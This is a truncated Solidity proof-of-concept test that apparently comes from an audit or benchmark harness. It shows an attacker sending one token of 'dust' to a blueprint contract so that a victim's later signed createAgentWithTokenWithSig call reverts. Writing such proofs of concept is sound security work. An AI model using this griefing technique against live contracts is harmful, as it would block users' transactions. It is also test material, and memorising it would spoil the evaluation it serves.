// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9117_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);

        _protocol(address(blueprint));
        _setupPayment();

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        _victim(victim);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Probe before: legitimate signed createAgentWithTokenWithSig succeeds
        bytes memory dataBefore = _buildSignedCall(pk, bytes32(uint256(1)));
        vm.prank(victim);
        (bool okBefore,) = _probe("signedCreateAgent", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe failed");

        // Attacker dusts blueprint
        address attacker = address(0xBEEF);
        _attacker(attacker);
        mockToken.mint(attacker, 1);
        vm.prank(attacker);
        mockToken.transfer(address(blueprint), 1);

        // Probe after: fresh signed call should revert if vulnerable
        bytes memory dataAfter = _buildSignedCall(pk, bytes32(uint256(2)));
        vm.prank(victim);
       